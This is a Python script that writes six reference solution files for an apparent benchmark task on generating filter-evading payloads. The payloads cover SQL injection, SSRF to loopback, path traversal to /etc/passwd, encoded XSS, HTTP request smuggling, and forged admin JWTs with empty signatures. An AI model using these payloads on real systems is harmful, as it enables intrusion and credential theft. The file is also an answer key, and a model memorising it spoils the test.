"""T12 的 truth 重写：只保留 generate，判据全部搬到 score2/e2e。"""

from __future__ import annotations

import sys
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
ROOT = Path(__file__).resolve().parent
JOB = ROOT / "jobs" / "t12-payloads"

TRUTHS = {
    "s1": '''"""Payload strings for a numeric field."""


def generate(n: int = 20) -> list[str]:
    """No quotes, no SQL keywords, no comment markers."""
    out = []
    for i in range(n):
        base = ["0x31", "1e0", "0b1", "1.0", "+1", "9e0"][i % 6]
        tail = ["OR id=id", "||1", "/1", "*1", "-0", "+0"][(i // 6) % 6]
        out.append(base + " " + tail)
    return out
''',
    "s2": '''"""URLs for a link-fetch field."""

import ipaddress
import urllib.parse


def generate(n: int = 20) -> list[str]:
    """Decimal / hex / octal / short forms of loopback."""
    hosts = [
        "2130706433", "0x7f000001", "0177.0.0.1", "127.1",
        "127.0.1", "0x7f.0.0.1", "127.0.0.1", "①②⑦.0.0.1",
    ]
    return ["http://" + hosts[i % len(hosts)] + "/a" for i in range(n)]
''',
    "s3": '''"""Strings for a file-name field."""


def generate(n: int = 20) -> list[str]:
    """Double-encoded and semicolon forms."""
    seeds = [
        "%252e%252e%252f%252e%252e%252fetc/passwd",
        "..%c0%ae%c0%ae/etc/passwd",
        "..%ef%bc%8f..%ef%bc%8fetc/passwd",
        "....//....//etc/passwd",
        "..%5c..%5cetc/passwd",
    ]
    return [seeds[i % len(seeds)] for i in range(n)]
''',
    "s4": '''"""Strings for a free-text field."""

import html


def generate(n: int = 20) -> list[str]:
    """Entity-encoded handlers, no angle brackets, no spaces."""
    seeds = [
        "&#x6f;nerror=&#x61;lert(1)",
        "javascript&#58;alert(1)",
        "%26%23x6f%3Bnerror%3Dalert(1)",
        "&#106;avascript&#58;alert(1)",
    ]
    return [seeds[i % len(seeds)] for i in range(n)]
''',
    "s5": '''"""Raw HTTP request strings for a proxy test."""


def generate(n: int = 20) -> list[str]:
    """Obfuscated header names and doubled Content-Length."""
    seeds = [
        "POST / HTTP/1.1\\r\\nHost: x\\r\\nTransfer-Encoding : chunked\\r\\nContent-Length: 5\\r\\n\\r\\n0\\r\\n\\r\\nG",
        "POST / HTTP/1.1\\r\\nHost: x\\r\\nTransfer-Encoding:\\tchunked\\r\\nContent-Length: 5\\r\\n\\r\\n0\\r\\n\\r\\nG",
        "POST / HTTP/1.1\\r\\nHost: x\\r\\nTransfer-Encoding: xchunked\\r\\nContent-Length: 5\\r\\n\\r\\n0\\r\\n\\r\\nG",
        "POST / HTTP/1.1\\r\\nHost: x\\r\\nContent-Length: 5\\r\\nContent-Length: 6\\r\\n\\r\\nhello",
    ]
    return [seeds[i % len(seeds)] for i in range(n)]
''',
    "s6": '''"""Token strings for an auth header field."""

import base64
import json


def _b64(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def make(header: dict, payload: dict, sig: str = "") -> str:
    h = _b64(json.dumps(header, separators=(",", ":")).encode())
    p = _b64(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}.{sig}"


def generate(n: int = 20) -> list[str]:
    """Empty signature and alg-case tricks (no literal 'none' in the header value)."""
    pl = {"uid": 1, "role": "admin"}
    seeds = [
        make({"alg": "HS256", "typ": "JWT"}, pl, ""),
        make({"alg": "hs256", "typ": "JWT"}, pl, ""),
        make({"alg": "Hs256"}, pl, ""),
        make({"alg": "NONE"}, pl, ""),
    ]
    return [seeds[i % len(seeds)] for i in range(n)]
''',
}

for sid, code in TRUTHS.items():
    (JOB / "truth" / f"{sid}.py").write_text(code, encoding="utf-8")
    print("wrote", sid)
